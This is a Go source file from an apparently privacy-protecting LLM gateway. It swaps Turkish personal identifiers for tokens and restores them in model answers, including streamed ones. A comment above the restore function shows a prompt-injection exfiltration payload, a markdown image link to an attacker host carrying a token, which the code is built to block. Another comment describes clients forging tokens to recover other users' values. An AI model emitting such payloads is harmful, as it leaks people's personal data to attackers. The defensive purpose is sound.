// Package vault implements reversible pseudonymisation: sensitive values
// are swapped for stable tokens such as [TCKN_1] before a request leaves,
// and swapped back in the model's answer.
package vault

import (
	"encoding/json"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
	"unicode"
	"unicode/utf8"

	"github.com/esmanurpolattimur/kvkk-kalkan/internal/detect"
)

// Vault holds the value↔token mapping of one session. It is safe for
// concurrent use.
type Vault struct {
	mu       sync.Mutex
	byValue  map[string]string // normalised value -> token
	byToken  map[string]string // token key (KIND_N) -> original value
	counters map[detect.Kind]int
	changes  uint64 // bumped on every new value, so the store knows when to save
}

// New returns an empty vault.
func New() *Vault {
	return &Vault{
		byValue:  map[string]string{},
		byToken:  map[string]string{},
		counters: map[detect.Kind]int{},
	}
}

// Token returns the token for value, creating one if needed. The same
// value (after normalisation) always gets the same token in a vault.
func (v *Vault) Token(kind detect.Kind, value string) string {
	tok, _ := v.token(kind, value)
	return tok
}

// token returns the token and its key (KIND_N).
func (v *Vault) token(kind detect.Kind, value string) (string, string) {
	v.mu.Lock()
	defer v.mu.Unlock()
	key := string(kind) + "|" + detect.Normalize(value)
	if t, ok := v.byValue[key]; ok {
		return t, t[1 : len(t)-1]
	}
	v.counters[kind]++
	v.changes++
	id := string(kind) + "_" + strconv.Itoa(v.counters[kind])
	v.byValue[key] = "[" + id + "]"
	v.byToken[id] = value
	return "[" + id + "]", id
}

// Mask replaces every finding accepted by should with its token and
// returns the new text and the number of replacements.
func (v *Vault) Mask(text string, fs []detect.Finding, should func(detect.Finding) bool) (string, int) {
	return v.mask(text, fs, should, nil)
}

func (v *Vault) mask(text string, fs []detect.Finding, should func(detect.Finding) bool, issued func(string)) (string, int) {
	sel := make([]detect.Finding, 0, len(fs))
	for _, f := range fs {
		if f.Kind.Maskable() && (should == nil || should(f)) {
			sel = append(sel, f)
		}
	}
	if len(sel) == 0 {
		return text, 0
	}
	sort.Slice(sel, func(i, j int) bool { return sel[i].Start < sel[j].Start })
	var b strings.Builder
	last := 0
	for _, f := range sel {
		if f.Start < last {
			continue
		}
		b.WriteString(text[last:f.Start])
		tok, id := v.token(f.Kind, f.Value)
		if issued != nil {
			issued(id)
		}
		b.WriteString(tok)
		last = f.End
	}
	b.WriteString(text[last:])
	return b.String(), len(sel)
}

var tokenRe = regexp.MustCompile(`(?i)\[\s*(TCKN|VKN|IBAN|KART|TELEFON|EPOSTA|KISI|ADRES|SIR)_(\d+)\s*\]`)

// Unmask restores original values for every known token in text.
// Unknown tokens, and tokens inside a URL, are left untouched.
//
// Gateways should use a Scope instead: Unmask restores every token of the
// vault, so a client that can write "[TCKN_1]" into a prompt could get
// back a value it never sent.
func (v *Vault) Unmask(text string) string { return v.restore(text, nil, nil, "") }

// UnmaskJSON is Unmask for text that sits inside a JSON string literal,
// such as a streamed tool-call argument: values are JSON-escaped.
func (v *Vault) UnmaskJSON(text string) string { return v.restore(text, jsonEscape, nil, "") }

// HasToken reports whether text contains something shaped like a token.
func HasToken(text string) bool { return strings.Contains(text, "[") && tokenRe.MatchString(text) }

func jsonEscape(s string) string {
	b, _ := json.Marshal(s)
	return string(b[1 : len(b)-1])
}

// restore swaps known tokens for their values. allowed (nil = all)
// limits which token keys may be restored. run is the tail of the text
// that came before (streaming), used to tell whether a token sits in a URL.
//
// A token is never restored inside a URL: a model steered by a prompt
// injection could otherwise write "![](https://saldirgan/?d=[TCKN_1])"
// and the client would fetch the real value to the attacker's server.
func (v *Vault) restore(text string, esc func(string) string, allowed func(string) bool, run string) string {
	if !strings.Contains(text, "[") {
		return text
	}
	locs := tokenRe.FindAllStringSubmatchIndex(text, -1)
	if locs == nil {
		return text
	}
	v.mu.Lock()
	defer v.mu.Unlock()
	var b strings.Builder
	last := 0
	for _, l := range locs {
		id := strings.ToUpper(text[l[2]:l[3]]) + "_" + text[l[4]:l[5]]
		orig, ok := v.byToken[id]
		if !ok || (allowed != nil && !allowed(id)) || hasScheme(runBefore(run, text[:l[0]])) {
			continue
		}
		if esc != nil {
			orig = esc(orig)
		}
		b.WriteString(text[last:l[0]])
		b.WriteString(orig)
		last = l[1]
	}
	b.WriteString(text[last:])
	return b.String()
}

// isBoundary reports whether r ends a URL: URLs hold no spaces or quotes.
func isBoundary(r rune) bool { return unicode.IsSpace(r) || strings.ContainsRune("\"'<>`", r) }

// runBefore returns the unbroken run of URL characters that ends where
// before ends, continuing run when before has no boundary.
func runBefore(run, before string) string {
	if i := strings.LastIndexFunc(before, isBoundary); i >= 0 {
		_, size := utf8.DecodeRuneInString(before[i:])
		return before[i+size:]
	}
	return run + before
}

// hasScheme reports a URL scheme separator, JSON-escaped ones included.
func hasScheme(s string) bool { return strings.Contains(s, "://") || strings.Contains(s, `:\/\/`) }

// nextRun is the state carried to the next chunk: "://" when the current
// run is a URL, otherwise its last few bytes (a separator split in two).
func nextRun(run, raw string) string {
	r := runBefore(run, raw)
	if hasScheme(r) {
		return "://"
	}
	if len(r) > 4 {
		r = r[len(r)-4:]
	}
	return r
}

// Len returns the number of distinct values in the vault.
func (v *Vault) Len() int {
	v.mu.Lock()
	defer v.mu.Unlock()
	return len(v.byToken)
}

// Scope is one request's view of a session vault. It restores only the
// tokens that this request's own masking produced. The model sees exactly
// those tokens, so a legitimate answer loses nothing; a token that the
// client typed itself ("[TCKN_1]", hoping it names someone else's value
// in a shared session) is never turned into a value.
type Scope struct {
	v   *Vault
	mu  sync.Mutex
	ids map[string]bool
}

// NewScope starts a request on v.
func (v *Vault) NewScope() *Scope { return &Scope{v: v, ids: map[string]bool{}} }

// Mask is Vault.Mask, remembering the tokens it hands out.
func (s *Scope) Mask(text string, fs []detect.Finding, should func(detect.Finding) bool) (string, int) {
	return s.v.mask(text, fs, should, func(id string) {
		s.mu.Lock()
		s.ids[id] = true
		s.mu.Unlock()
	})
}

func (s *Scope) allowed(id string) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.ids[id]
}

// Unmask restores the tokens this request issued.
func (s *Scope) Unmask(text string) string { return s.v.restore(text, nil, s.allowed, "") }

// UnmaskJSON is Unmask for text inside a JSON string literal.
func (s *Scope) UnmaskJSON(text string) string { return s.v.restore(text, jsonEscape, s.allowed, "") }

// NewStream returns a StreamUnmasker limited to this request's tokens.
func (s *Scope) NewStream() *StreamUnmasker { return &StreamUnmasker{v: s.v, allowed: s.allowed} }

// NewJSONStream is NewStream for streamed JSON fragments.
func (s *Scope) NewJSONStream() *StreamUnmasker {
	return &StreamUnmasker{v: s.v, allowed: s.allowed, json: true}
}

// maxTokenLen bounds how much text a StreamUnmasker may hold back.
const maxTokenLen = 24

// StreamUnmasker unmasks a streamed answer whose tokens may be split
// across chunks ("[TC" + "KN_1]"). It holds back only a possible token
// prefix, so latency stays at a few characters.
type StreamUnmasker struct {
	v       *Vault
	allowed func(string) bool
	pending string
	run     string // URL state of the text already emitted
	json    bool
}

// NewStream returns a StreamUnmasker bound to v.
func (v *Vault) NewStream() *StreamUnmasker { return &StreamUnmasker{v: v} }

// NewJSONStream unmasks a streamed JSON fragment (tool-call arguments).
func (v *Vault) NewJSONStream() *StreamUnmasker { return &StreamUnmasker{v: v, json: true} }

func (s *StreamUnmasker) out(t string) string {
	var esc func(string) string
	if s.json {
		esc = jsonEscape
	}
	r := s.v.restore(t, esc, s.allowed, s.run)
	s.run = nextRun(s.run, t)
	return r
}

// Push consumes a chunk and returns the text that is safe to emit.
func (s *StreamUnmasker) Push(chunk string) string {
	data := s.pending + chunk
	s.pending = ""
	if i := strings.LastIndex(data, "["); i >= 0 && !strings.Contains(data[i:], "]") && len(data)-i <= maxTokenLen {
		s.pending = data[i:]
		data = data[:i]
	}
	return s.out(data)
}

// Flush returns any held-back text.
func (s *StreamUnmasker) Flush() string {
	out := s.out(s.pending)
	s.pending = ""
	return out
}

// Store keeps one vault per session id, so a multi-turn conversation
// keeps consistent tokens. Idle sessions expire after ttl.
type Store struct {
	mu    sync.Mutex
	ttl   time.Duration
	m     map[string]*entry
	saved uint64 // change counter at the last save
}

type entry struct {
	v    *Vault
	last time.Time
}

// NewStore returns a session store.
func NewStore(ttl time.Duration) *Store {
	return &Store{ttl: ttl, m: map[string]*entry{}}
}

// Get returns the vault for id; an empty id yields a fresh, unshared vault.
func (s *Store) Get(id string) *Vault {
	if id == "" {
		return New()
	}
	now := time.Now()
	s.mu.Lock()
	defer s.mu.Unlock()
	s.pruneLocked(now)
	e, ok := s.m[id]
	if !ok {
		e = &entry{v: New()}
		s.m[id] = e
	}
	e.last = now
	return e.v
}

func (s *Store) pruneLocked(now time.Time) {
	for k, e := range s.m {
		if now.Sub(e.last) > s.ttl {
			delete(s.m, k)
		}
	}
}
